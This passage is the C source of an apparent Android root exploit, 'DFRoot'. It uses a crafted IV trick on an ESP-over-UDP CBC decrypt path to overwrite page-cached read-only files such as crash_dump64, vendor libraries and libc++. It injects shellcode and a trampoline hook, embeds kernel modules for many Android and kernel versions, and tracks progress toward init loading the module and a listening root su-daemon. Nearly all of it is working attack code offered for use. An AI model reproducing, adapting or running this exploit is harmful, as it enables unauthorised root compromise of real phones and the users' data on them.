#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <signal.h>
#include <sys/system_properties.h>
#include <time.h>
#include <dirent.h>
#include <sys/utsname.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "aes256.h"

#define eos(s) (s + strlen(s))

static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump64";
static char    *libcxx_ko_target;

static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint8_t  g_aes_key[32];
static uint32_t g_seq = 1;
struct PatchRestore {
    const char *lib;
    uint64_t    tramp_aligned;
    uint8_t     tramp_orig[16];
    uint64_t    shell_off;
    uint32_t    shell_padded;
    char        shell_orig[2048];  /* r9s: 1712-byte instrumented shellcode must fit */
    int         valid;
};

static struct PatchRestore g_libcxx_r;

/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * When kernel CBC-decrypts: plaintext = AES_DEC(key, ciphertext) XOR IV
 *   = AES_DEC(key, old_content) XOR IV
 *   = AES_DEC(key, old_content) XOR (AES_DEC(key, old_content) XOR desired)
 *   = desired
 */
static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16], uint8_t iv[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

/* vfork + exec crash_dump64 (splicehelper); dup2 write_fd onto target_fd in child.
 * Pass mode="r" for read, NULL for write-splice.
 * Returns waitpid status, or -1 if clone fails (already logged).
 */
static int spawn_crash_dump(off_t offset, int write_fd, int target_fd, const char *mode)
{
    char offstr[24];
    snprintf(offstr, sizeof(offstr), "%ld", (long)offset);
    int pid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (pid < 0) { printf("vfork failed: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        if (write_fd != target_fd && dup2(write_fd, target_fd) < 0) _exit(1);
        if (mode)
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, mode, NULL);
        else
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, NULL);
        _exit(1);
    }
    int st = 0;
    TEMP_FAILURE_RETRY(waitpid(pid, &st, 0));
    return st;
}

/* Read 16 bytes from vendor file at offset using crash_dump bridge (read mode).
 */
static int read_vendor_content(off_t offset, uint8_t buf[16]) {
    int rdpipe[2];
    if (pipe(rdpipe) < 0) { printf("pipe failed: %s\n", strerror(errno)); return -1; }

    int status = spawn_crash_dump(offset, rdpipe[1], 0, "r");
    close(rdpipe[1]);
    int n = 0;
    if (status >= 0 && WIFEXITED(status) && WEXITSTATUS(status) == 0)
        n = (int)TEMP_FAILURE_RETRY(read(rdpipe[0], buf, 16));
    close(rdpipe[0]);
    if (status < 0) return -1;
    if (n != 16) {
        if (WIFEXITED(status)) {
            static const char *const exit_meanings[] = {
                [0] = "success",
                [1] = "open vendor file failed or read returned < 16 bytes",
                [2] = "write to pipe returned < 16 bytes",
                [3] = "OUT_FD is not a pipe (fd sanitized by SELinux domain transition?)",
            };
            int ec = WEXITSTATUS(status);
            const char *meaning = (ec < 4) ? exit_meanings[ec] : "unknown";
            printf("read_vendor at 0x%lx got %d bytes: %s\n",
                     (long)offset, n, meaning);
        } else if (WIFSIGNALED(status))
            printf("read_vendor at 0x%lx got %d bytes: signal %d\n",
                     (long)offset, n, WTERMSIG(status));
        else
            printf("read_vendor at 0x%lx got %d bytes: status 0x%x\n",
                     (long)offset, n, status);
        return -1;
    }
    return 0;
}

/* Send one CBC write.
 * ESP layout: SPI(4) + Seq(4) + IV(16) + ciphertext==file_page(16) = 40 bytes.
 * use_helper=0: splice file_fd page directly (system file, untrusted_app can open)
 * use_helper=1: exec crash_dump64 (splicehelper splice mode) to put vendor page in pipe
 * sk_send: connected UDP socket, created once by patch_file_cbc and reused across writes.
 */
static int do_one_write_cbc(int pipe_rd, int pipe_wr, int sk_send, int file_fd, off_t offset,
                            const uint8_t iv[16], int use_helper) {
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(g_seq++);
    memcpy(hdr + 8, iv, 16);

    struct iovec iov = {.iov_base = hdr, .iov_len = 24};
    if (vmsplice(pipe_wr, &iov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice hdr failed: %s\n", strerror(errno)); return -1;
    }

    if (use_helper) {
        int st = spawn_crash_dump(offset, pipe_wr, 1, NULL);
        if (st < 0) return -1;
        if (!(WIFEXITED(st) && WEXITSTATUS(st) == 0)) {
            printf("splice helper failed status=0x%x\n", st);
            return -1;
        }
    } else {
        off_t off = offset;
        if (splice(file_fd, &off, pipe_wr, NULL, 16, SPLICE_F_MOVE) != 16) {
            printf("splice file failed: %s\n", strerror(errno)); return -1;
        }
    }

    ssize_t s = splice(pipe_rd, NULL, sk_send, NULL, 40, 0);
    if (s != 40) { printf("splice pipe->udp: %zd expected 40\n", s); return -1; }
    return 0;
}

/* Patch len bytes of payload into file starting at file offset foff.
 * Writes in 16-byte CBC blocks.
 * For system files (use_helper=0): reads old_content with pread().
 * For vendor files (use_helper=1): reads old_content via crash_dump bridge.
 * len must be a multiple of 16.
 */
static int patch_file_cbc(const char *path, const char *payload, size_t len,
                           size_t foff, int use_helper) {
    if (len % 16 != 0) {
        printf("patch_file_cbc: len=%zu not multiple of 16\n", len);
        return -1;
    }

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) { printf("socket failed: %s\n", strerror(errno)); return -1; }
    int opt = 1;
    setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0)
        printf("bind port %d failed: %s\n", g_sender_port, strerror(errno));
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sk_send); return -1;
    }

    int file_fd = -1;
    if (!use_helper) {
        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            printf("open %s failed: %s\n", path, strerror(errno));
            close(sk_send); return -1;
        }
    }

    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        if (!use_helper) close(file_fd);
        close(sk_send);
        return -1;
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off_t off = (off_t)(foff + i * 16);
        uint8_t old_content[16] = {0};

        if (use_helper) {
            if (read_vendor_content(off, old_content) < 0) {
                rc = -1; break;
            }
        } else {
            if (pread(file_fd, old_content, 16, off) != 16) {
                printf("pread at 0x%lx failed: %s\n", (long)off, strerror(errno));
                rc = -1; break;
            }
        }

        uint8_t desired[16] = {0};
        memcpy(desired, payload + i * 16, 16);

        uint8_t iv[16];
        compute_iv(old_content, desired, iv);

        if (do_one_write_cbc(pfd[0], pfd[1], sk_send, file_fd, off, iv, use_helper) < 0) {
            printf("write #%zu at 0x%lx failed\n", i, (long)off);
            rc = -1; break;
        }
    }

    close(pfd[0]); close(pfd[1]);
    if (!use_helper) close(file_fd);
    close(sk_send);
    if (rc == 0) printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    return rc;
}

/* ---- KO and splicehelper blobs ---- */

extern char libcxx_start[];
extern char libcxx_data[];
extern uint32_t libcxx_len;
extern char libcxx_first_inst_copy[];
extern uint32_t libcxx_ko_target_off;

asm(
    ".section .rodata\n"
    ".global dfroot_ko_12_5_10_start\n.global dfroot_ko_12_5_10_end\n"
    "dfroot_ko_12_5_10_start:\n.incbin \"ko/dfroot-android12-5.10.ko\"\ndfroot_ko_12_5_10_end:\n"
    ".global dfroot_ko_13_5_10_start\n.global dfroot_ko_13_5_10_end\n"
    "dfroot_ko_13_5_10_start:\n.incbin \"ko/dfroot-android13-5.10.ko\"\ndfroot_ko_13_5_10_end:\n"
    ".global dfroot_ko_13_5_15_start\n.global dfroot_ko_13_5_15_end\n"
    "dfroot_ko_13_5_15_start:\n.incbin \"ko/dfroot-android13-5.15.ko\"\ndfroot_ko_13_5_15_end:\n"
    ".global dfroot_ko_14_5_15_start\n.global dfroot_ko_14_5_15_end\n"
    "dfroot_ko_14_5_15_start:\n.incbin \"ko/dfroot-android14-5.15.ko\"\ndfroot_ko_14_5_15_end:\n"
    ".global dfroot_ko_14_6_1_start\n.global dfroot_ko_14_6_1_end\n"
    "dfroot_ko_14_6_1_start:\n.incbin \"ko/dfroot-android14-6.1.ko\"\ndfroot_ko_14_6_1_end:\n"
    ".global dfroot_ko_15_6_6_start\n.global dfroot_ko_15_6_6_end\n"
    "dfroot_ko_15_6_6_start:\n.incbin \"ko/dfroot-android15-6.6.ko\"\ndfroot_ko_15_6_6_end:\n"
    ".global dfroot_ko_16_6_12_start\n.global dfroot_ko_16_6_12_end\n"
    "dfroot_ko_16_6_12_start:\n.incbin \"ko/dfroot-android16-6.12.ko\"\ndfroot_ko_16_6_12_end:\n"
    ".global dfroot_ko_17_6_18_start\n.global dfroot_ko_17_6_18_end\n"
    "dfroot_ko_17_6_18_start:\n.incbin \"ko/dfroot-android17-6.18.ko\"\ndfroot_ko_17_6_18_end:\n"
    ".global dfroot_ko_16_5_4_start\n.global dfroot_ko_16_5_4_end\ndfroot_ko_16_5_4_start:\n.incbin \"ko/dfroot-android16-5.4.ko\"\ndfroot_ko_16_5_4_end:\n"
);

asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper\"\nsplice_helper_end:\n"
);

extern char dfroot_ko_12_5_10_start[], dfroot_ko_12_5_10_end[];
extern char dfroot_ko_13_5_10_start[], dfroot_ko_13_5_10_end[];
extern char dfroot_ko_13_5_15_start[], dfroot_ko_13_5_15_end[];
extern char dfroot_ko_14_5_15_start[], dfroot_ko_14_5_15_end[];
extern char dfroot_ko_14_6_1_start[],  dfroot_ko_14_6_1_end[];
extern char dfroot_ko_15_6_6_start[],  dfroot_ko_15_6_6_end[];
extern char dfroot_ko_16_6_12_start[], dfroot_ko_16_6_12_end[];
extern char dfroot_ko_17_6_18_start[], dfroot_ko_17_6_18_end[];
extern char dfroot_ko_16_5_4_start[], dfroot_ko_16_5_4_end[];
extern char splice_helper_start[], splice_helper_end[];

struct KoImage { int android_release, kver_major, kver_minor; const char *start, *end; };

static const struct KoImage *select_ko_image(int andr, int major, int minor) {
    static const struct KoImage imgs[] = {
        {12, 5, 10, dfroot_ko_12_5_10_start, dfroot_ko_12_5_10_end},
        {13, 5, 10, dfroot_ko_13_5_10_start, dfroot_ko_13_5_10_end},
        {13, 5, 15, dfroot_ko_13_5_15_start, dfroot_ko_13_5_15_end},
        {14, 5, 15, dfroot_ko_14_5_15_start, dfroot_ko_14_5_15_end},
        {14, 6,  1, dfroot_ko_14_6_1_start,  dfroot_ko_14_6_1_end},
        {15, 6,  6, dfroot_ko_15_6_6_start,  dfroot_ko_15_6_6_end},
        {16, 6, 12, dfroot_ko_16_6_12_start, dfroot_ko_16_6_12_end},
        {16, 5,  4, dfroot_ko_16_5_4_start, dfroot_ko_16_5_4_end},
        {17, 6, 18, dfroot_ko_17_6_18_start, dfroot_ko_17_6_18_end},
    };
    const struct KoImage *fb = NULL;
    for (size_t i = 0; i < sizeof(imgs)/sizeof(imgs[0]); i++) {
        if (imgs[i].kver_major != major || imgs[i].kver_minor != minor) continue;
        if (imgs[i].android_release == andr) return &imgs[i];
        if (!fb) fb = &imgs[i];
    }
    return fb;
}

static int read_device_versions(int *andr, int *major, int *minor) {
    struct utsname u;
    if (uname(&u) != 0) return -1;
    if (sscanf(u.release, "%d.%d", major, minor) != 2) return -1;
    const char *m = strstr(u.release, "android");
    if (!m) {
        printf("uname -r is missing Android version, reading system properties\n");

        char vendor_ver[PROP_VALUE_MAX];
        memset(vendor_ver, 0, sizeof(vendor_ver));
        __system_property_get("ro.vendor.build.version.release", vendor_ver);
        if (!vendor_ver[0])
            __system_property_get("ro.build.version.release", vendor_ver);

        char release[16];
        snprintf(release, sizeof(release), "android%s", vendor_ver);

        m = release;
    }
    *andr = atoi(m + 7);
    return (*andr > 0) ? 0 : -1;
}

/* Pad payload to a multiple of 16 bytes in a heap buffer. Caller must free(). */
static char *pad16(const char *data, size_t len, size_t *out_len) {
    size_t padded = (len + 15) & ~(size_t)15;
    char *buf = calloc(1, padded);
    if (buf) memcpy(buf, data, len);
    *out_len = padded;
    return buf;
}

/* Write splicehelper into crash_dump64 page cache. */
static int patch_helper(void) {
    size_t len;
    char *buf = pad16(splice_helper_start,
                      (size_t)(splice_helper_end - splice_helper_start), &len);
    if (!buf) { printf("patch: crash_dump64 - pad16 alloc failed\n"); return -1; }
    printf("patch: crash_dump64 <- splicehelper (%zu bytes)\n", len);
    /* r25: the 23:20 lesson - right after boot the freshly-written page can be
     * evicted before the read-back, and one stale read is NOT "not vulnerable"
     * (the 22:36 run proved the write works). Re-warm, re-write, re-verify. */
    for (int t = 1; t <= 6; t++) {
        int ret = patch_file_cbc(kCrashDump, buf, len, 0, 0);
        if (ret) { free(buf); printf("patch: crash_dump64 patch failed: %d\n", ret); return ret; }

        uint8_t verify[16];
        int vfd = open(kCrashDump, O_RDONLY);
        ssize_t n = 0;
        if (vfd >= 0) {
            posix_fadvise(vfd, 0, 0, POSIX_FADV_WILLNEED);
            n = pread(vfd, verify, 16, 16);
            close(vfd);
        }
        if (n == 16 && memcmp(verify, buf + 16, 16) == 0) {
            if (t > 1) printf("patch: crash_dump64 verify OK on try %d\n", t);
            free(buf);
            return 0;
        }
        printf("patch: crash_dump64 verify stale (try %d) - re-warming\n", t);
        usleep(700000);
        int wfd = open(kCrashDump, O_RDONLY);
        if (wfd >= 0) { posix_fadvise(wfd, 0, 0, POSIX_FADV_WILLNEED); close(wfd); }
    }
    printf("patch: crash_dump64 verify stale after 6 tries - not vulnerable THIS boot\n");
    free(buf);
    return -1;
}

/* bridge health: test-read through the crash_dump helper; on failure re-warm
 * and re-patch the helper (idempotent) before any module write is attempted */
static int read_rb_retry(off_t off, uint8_t *rb) {
    for (int t = 0; t < 4; t++) {
        if (read_vendor_content(off, rb) == 0) return 0;
        int fd = open(libcxx_ko_target, O_RDONLY);
        if (fd >= 0) { posix_fadvise(fd, 0, 0, POSIX_FADV_WILLNEED); close(fd); }
        usleep(500000);
    }
    return -1;
}
static int ensure_bridge(void) {
    uint8_t rb[16];
    for (int t = 1; t <= 8; t++) {
        if (read_vendor_content(0, rb) == 0) {
            if (t > 1) printf("bridge warm-up: OK on try %d\n", t);
            return 0;
        }
        printf("bridge warm-up: try %d failed - re-warming + re-patching crash_dump64\n", t);
        int fd = open(kCrashDump, O_RDONLY);
        if (fd >= 0) { posix_fadvise(fd, 0, 0, POSIX_FADV_WILLNEED); close(fd); }
        fd = open(libcxx_ko_target, O_RDONLY);
        if (fd >= 0) { posix_fadvise(fd, 0, 0, POSIX_FADV_WILLNEED); close(fd); }
        usleep(700000);
        patch_helper();
    }
    printf("bridge warm-up: FAILED after 8 tries - bridge unusable this boot\n");
    return -1;
}

static int patch_ko(void) {
    int andr = 0, major = 0, minor = 0;
    if (read_device_versions(&andr, &major, &minor) != 0) {
        printf("Can't parse kernel version - Non-GKI device? (unsupported)\n"); return 1;
    }
    const struct KoImage *ko = select_ko_image(andr, major, minor);
    if (!ko) {
        printf("Unsupported kernel %d.%d android %d\n", major, minor, andr); return 1;
    }
    printf("Using KMI: android%d-%d.%d\n",
             ko->android_release, ko->kver_major, ko->kver_minor);

    size_t len;
    char *buf = pad16(ko->start, (size_t)(ko->end - ko->start), &len);
    if (!buf) { printf("patch: %s - pad16 alloc failed\n", libcxx_ko_target); return -1; }
    printf("patch: %s <- dfroot.ko (%zu bytes)\n", libcxx_ko_target, len);
    int ret = -1;
    for (int attempt = 1; attempt <= 3; attempt++) {
        if (ensure_bridge() != 0) { ret = -1; break; }
        ret = patch_file_cbc(libcxx_ko_target, buf, len, 0, 1);
        if (!ret) break;
        printf("module write attempt %d failed - retrying with bridge re-warm\n", attempt);
    }
    if (!ret) {
        size_t bad = 0, unread = 0;
        for (size_t i = 0; i < len; i += 16) {
            uint8_t rb[16];
            if (read_rb_retry((off_t)i, rb) < 0) { unread++; continue; }
            if (memcmp(rb, buf + i, 16) != 0) bad++;
        }
        printf("verify: %zu mismatched, %zu unreadable / %zu blocks\n", bad, unread, len / 16);
        for (int round = 1; (bad || unread) && round <= 3; round++) {
            int rfd = open(libcxx_ko_target, O_RDONLY);
            if (rfd >= 0) { posix_fadvise(rfd, 0, 0, POSIX_FADV_WILLNEED); close(rfd); }
            usleep(200000);
            size_t fixed = 0;
            for (size_t i = 0; i < len; i += 16) {
                uint8_t rb[16];
                if (read_rb_retry((off_t)i, rb) == 0 && memcmp(rb, buf + i, 16) == 0) continue;
                if (ensure_bridge() != 0) continue;
                if (patch_file_cbc(libcxx_ko_target, (char *)buf + i, 16, i, 1) == 0) fixed++;
            }
            bad = unread = 0;
            for (size_t i = 0; i < len; i += 16) {
                uint8_t rb[16];
                if (read_rb_retry((off_t)i, rb) < 0) { unread++; continue; }
                if (memcmp(rb, buf + i, 16) != 0) bad++;
            }
            printf("repair round %d: fixed %zu, %zu mismatched, %zu unreadable remain\n", round, fixed, bad, unread);
        }
        if (bad || unread) { free(buf); printf("verify: repair failed - aborting before trigger\n"); return -1; }
        printf("verify: CLEAN - all 16-byte blocks match the module\n");
    }
    free(buf);
    if (ret) printf("patch: %s patch failed: %d\n", libcxx_ko_target, ret);
    return ret;

}

static void cleanup(void) {
    if (!g_libcxx_r.valid) return;
    printf("\n=== cleanup ===\n");
    printf("restoring trampoline in %s\n", g_libcxx_r.lib);
    patch_file_cbc(g_libcxx_r.lib, (char *)g_libcxx_r.tramp_orig, 16,
                   (size_t)g_libcxx_r.tramp_aligned, 0);
    printf("restoring shellcode in %s\n", g_libcxx_r.lib);
    patch_file_cbc(g_libcxx_r.lib, g_libcxx_r.shell_orig, g_libcxx_r.shell_padded,
                   (size_t)g_libcxx_r.shell_off, 0);
}

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size);

static int patch_hook(const char *lib, const char *sym,
                      char *stage_data, uint32_t stage_len, char *stage_start,
                      char *first_inst_copy, struct PatchRestore *restore) {
    const uint32_t BRANCH = 0x14000000;
    uint32_t start_delta = (uint32_t)(stage_start - stage_data);

    size_t padded; char *buf = pad16(stage_data, stage_len, &padded);
    if (!buf) { printf("patch: %s - pad16 alloc failed\n", lib); return -1; }

    if (padded > sizeof(restore->shell_orig)) {
        printf("shellcode too large to save (%zu)\n", padded);
        free(buf); return -1;
    }

    uint64_t hook_off, shell_off; uint32_t first_insn;
    printf("Finding symbol offsets for %s:\n", lib);
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn, padded)) {
        printf("failed to find offsets for %s\n", lib); free(buf); return 1;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%u\n", hook_off, shell_off, stage_len);

    uint32_t hook_insn = BRANCH | (((shell_off + start_delta - hook_off) >> 2) & 0x3ffffff);

    if (first_insn == hook_insn) {
        printf("%s already patched\n", lib); free(buf); return 0;
    }
    uint32_t jmpback = BRANCH |
        (((hook_off + 4) - (shell_off + stage_len - 4)) >> 2 & 0x3ffffff);
    *(uint32_t *)&buf[stage_len - 4] = jmpback;
    *(uint32_t *)&buf[first_inst_copy - stage_data] = first_insn;

    uint64_t aligned = hook_off & ~(uint64_t)15;
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { printf("open %s failed: %s\n", lib, strerror(errno)); free(buf); return -1; }
    int ok = pread(fd, restore->shell_orig, padded,  (off_t)shell_off) == (ssize_t)padded
          && pread(fd, restore->tramp_orig, 16,       (off_t)aligned)  == 16;
    close(fd);
    if (!ok) { printf("pread %s save failed\n", lib); free(buf); return -1; }

    restore->lib           = lib;
    restore->shell_off     = shell_off;
    restore->shell_padded  = (uint32_t)padded;
    restore->tramp_aligned = aligned;
    restore->valid         = 1;

    printf("patch: %s <- shellcode (%zu bytes)\n", lib, padded);
    int ret = patch_file_cbc(lib, buf, padded, shell_off, 0);
    free(buf);
    if (ret) { printf("patch: %s shellcode patch failed: %d\n", lib, ret); return ret; }

    int pos = (int)(hook_off & 15);
    uint8_t blk[16];
    memcpy(blk, restore->tramp_orig, 16);
    memcpy(&blk[pos], &hook_insn, 4);
    printf("patch: %s <- trampoline (16 bytes)\n", lib);
    int ret2 = patch_file_cbc(lib, (char *)blk, 16, (size_t)aligned, 0);
    if (ret2) printf("patch: %s trampoline patch failed: %d\n", lib, ret2);
    return ret2;
}

static int createOrphanProcess(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static const char *detect_ko_target(void) {
    static const char *const candidates[] = {
        "/vendor/lib64/libdualcam_refocus_image.so",
        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefrighthw.so",
        "/vendor/lib64/libstagefright_aidl_bufferpool2.so",
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        if (access(candidates[i], F_OK) == 0)
            return candidates[i];
    }
    return candidates[0];
}

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len) {
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static void usage(const char *argv0) {
    fprintf(stderr,
            "usage: %s --encap-port N --sender-port N --spi N --aes-key HEX\n", argv0);
}

static int setup(int argc, char **argv) {
    int encap_port = 0, sender_port = 0;
    uint32_t spi = 0;
    uint8_t aes_key[32];
    int have_aes = 0;

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--encap-port") && i + 1 < argc)
            encap_port = atoi(argv[++i]);
        else if (!strcmp(a, "--sender-port") && i + 1 < argc)
            sender_port = atoi(argv[++i]);
        else if (!strcmp(a, "--spi") && i + 1 < argc)
            spi = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(a, "--aes-key") && i + 1 < argc)
            have_aes = hex_to_bytes(argv[++i], aes_key, sizeof(aes_key)) == 0;
        else { usage(argv[0]); return 2; }
    }
    if (!encap_port || !sender_port || !spi || !have_aes) {
        usage(argv[0]); return 2;
    }

    g_encap_port  = encap_port;
    g_sender_port = sender_port;
    g_spi         = spi;
    g_seq         = 1;
    memcpy(g_aes_key, aes_key, 32);

    const char *ko_target = detect_ko_target();
    libcxx_ko_target = libcxx_data + libcxx_ko_target_off;
    strncpy(libcxx_ko_target, ko_target, 63);
    libcxx_ko_target[63] = '\0';

    printf("=== setup ===\n");
    printf("found ko_target: %s\n", ko_target);
    printf("encap port: %d\n", encap_port);
    printf("spi: 0x%x\n", spi);
    return 0;
}

/* ---- r9s patch layer (r5: dfr0 verdict + takeover-fire) ---- (anomia engine v14 heritage, grafted onto DFRoot) ---- */
static const char kLogDir[]  = "/data/user_de/0/df.root/files/logs";
static const char kMirrorD[] = "/storage/emulated/0/Android/data/df.root/files";
static int g_dlog_a = -1, g_dlog_b = -1;
static int g_dlog_c = -1, g_dlog_d = -1;   /* r16: app's own log + Download stream */

static void mkdir_p2(const char *path, mode_t m) {
    char tmp[512];
    snprintf(tmp, sizeof(tmp), "%s", path);
    for (char *p = tmp + 1; *p; p++)
        if (*p == '/') { *p = 0; mkdir(tmp, m); *p = '/'; }
    mkdir(tmp, m);
}
static void dlog2_open(void) {
    mkdir_p2(kLogDir, 0700);
    mkdir_p2(kMirrorD, 0755);
    if (g_dlog_a < 0) g_dlog_a = open("/data/user_de/0/df.root/files/logs/daemon.log", O_WRONLY|O_CREAT|O_APPEND|O_CLOEXEC, 0644);
    if (g_dlog_b < 0) g_dlog_b = open("/storage/emulated/0/Android/data/df.root/files/daemon.log", O_WRONLY|O_CREAT|O_APPEND|O_CLOEXEC, 0644);
    /* r16 STREAMING: also write every line into (c) the app's own run report
     * (newest non-daemon file in kLogDir) and (d) Downloads/df-daemon.log.
     * r15 lesson: a single end-of-run append LOSES the race against the app's
     * log snapshot at the 300s mark. Streaming leaves no window. */
    if (g_dlog_c < 0) {
        DIR *d = opendir(kLogDir);
        if (d) {
            struct dirent *e; char best[512]; long best_m = -1; best[0] = 0;
            struct stat st;
            while ((e = readdir(d)) != NULL) {
                if (e->d_name[0] == '.') continue;
                if (!strcmp(e->d_name, "daemon.log") || !strcmp(e->d_name, "daemon.pid")) continue;
                char pth[1024];
                snprintf(pth, sizeof(pth), "%s/%s", kLogDir, e->d_name);
                if (stat(pth, &st) != 0 || !S_ISREG(st.st_mode)) continue;
                if (st.st_size < 64) continue;
                if (st.st_mtime > best_m) { best_m = (long)st.st_mtime; snprintf(best, sizeof(best), "%s", pth); }
            }
            closedir(d);
            if (best[0]) g_dlog_c = open(best, O_WRONLY|O_APPEND|O_CLOEXEC, 0644);
        }
    }
    if (g_dlog_d < 0) g_dlog_d = open("/storage/emulated/0/Download/df-daemon.log", O_WRONLY|O_CREAT|O_APPEND|O_CLOEXEC, 0644);
}
static void dlog2(const char *fmt, ...) __attribute__((format(printf,1,2)));
static void dlog2(const char *fmt, ...) {
    char buf[576]; char ts[32]; struct tm tmv; time_t now = time(NULL);
    localtime_r(&now, &tmv);
    int tn = snprintf(ts, sizeof(ts), "[%02d:%02d:%02d] ", tmv.tm_hour, tmv.tm_min, tmv.tm_sec);
    va_list ap; va_start(ap, fmt);
    int n = vsnprintf(buf + tn, sizeof(buf) - tn - 2, fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    n += tn; if (n > (int)sizeof(buf) - 2) n = (int)sizeof(buf) - 2;
    buf[n++] = '\n';
    if (g_dlog_a >= 0) { ssize_t w = write(g_dlog_a, buf, (size_t)n); (void)w; fsync(g_dlog_a); }
    if (g_dlog_c >= 0) { ssize_t w = write(g_dlog_c, buf, (size_t)n); (void)w; fsync(g_dlog_c); }
    if (g_dlog_d >= 0) { ssize_t w = write(g_dlog_d, buf, (size_t)n); (void)w; fsync(g_dlog_d); }
    if (g_dlog_b >= 0) { ssize_t w = write(g_dlog_b, buf, (size_t)n); (void)w; }
}

/* v11.9 pre-warm law: pull splice targets into page cache BEFORE any bridge exec */
static void prewarm_pagecache(void) {
    static const char *paths[] = {
        "/vendor/lib64/libdualcam_refocus_image.so",
        "/vendor/lib64/libstagefrighthw.so",
        "/apex/com.android.runtime/bin/crash_dump64",
        "/system/lib64/libc++.so",
    };
    for (size_t i = 0; i < sizeof(paths)/sizeof(paths[0]); i++) {
        int fd = open(paths[i], O_RDONLY);
        if (fd < 0) { printf("pre-warm: %s open failed: %s\n", paths[i], strerror(errno)); continue; }
        posix_fadvise(fd, 0, 0, POSIX_FADV_WILLNEED);
        close(fd);
        printf("pre-warm: %s (WILLNEED)\n", paths[i]);
    }
    usleep(300000);
}

static int createOrphanProcess(void);

static void daemon_takeover(void) {
    FILE *f = fopen("/data/user_de/0/df.root/files/logs/daemon.pid", "r");
    if (f) {
        int old = 0;
        if (fscanf(f, "%d", &old) == 1 && old > 1 && kill((pid_t)old, 0) == 0) {
            printf("previous daemon alive (pid %d) - takeover\n", old);
            kill((pid_t)old, SIGKILL);
            usleep(200000);
        }
        fclose(f);
    }
}

struct DfMarker { const char *path; const char *msg; };
static const struct DfMarker df_markers[] = {
    { "/dev/dfM0",    "r15: HOOK SITE EXECUTING (pre-gate proof)" },
    { "/dev/dfG1",    "r15: uid gate REJECTED (unexpected - init is uid 0)" },
    { "/dev/dfT1",    "r15: tid gate REJECTED - init logs from a NON-MAIN thread!" },
    { "/dev/df",      "mutex acquired - INIT is executing our zero-process loader" },
    { "/dev/dfH",     "hook: fired fresh this run" },
    { "/dev/dfS0",    "r14: setcon (dyntransition) attempted" },
    { "/dev/dfS1",    "r14: attr/current OPEN FAILED (setcon blocked)" },
    { "/dev/dfI0",    "r14: finit_module RETURNED 0 - INIT LOADED THE MODULE ITSELF" },
    { "/dev/dfI1",    "r14: finit_module DENIED (-1: SELinux module_load / capability)" },
    { "/dev/dfI2",    "r14: finit_module FAILED (other errno)" },
    { "/dev/dfN1",    "r14: module file OPEN FAILED" },
    { "/dev/dfW0",    "r19: su-daemon SPAWN ATTEMPTED (raw_clone CLONE_PARENT)" },
    { "/dev/dfW2",    "r19: DAEMON ALIVE - first instructions executed" },
    { "/dev/dfW3",    "r24: *** SU-DAEMON LISTENING (abstract @anomia.sud) - ROOT CHANNEL OPEN ***" },
    { "/dev/dfW1",    "r22: clone returned to init - daemon pid live" },
    { "/dev/dfE1",    "r19: daemon socket setup FAILED (socket/bind/listen)" },
    { "/dev/dfE2",    "r22: CLONE FAILED inside init (ret<0 - no daemon exists)" },
};
#define DFMK_N (sizeof(df_markers)/sizeof(df_markers[0]))

/* fork observer: record every process init spawns after the trigger.
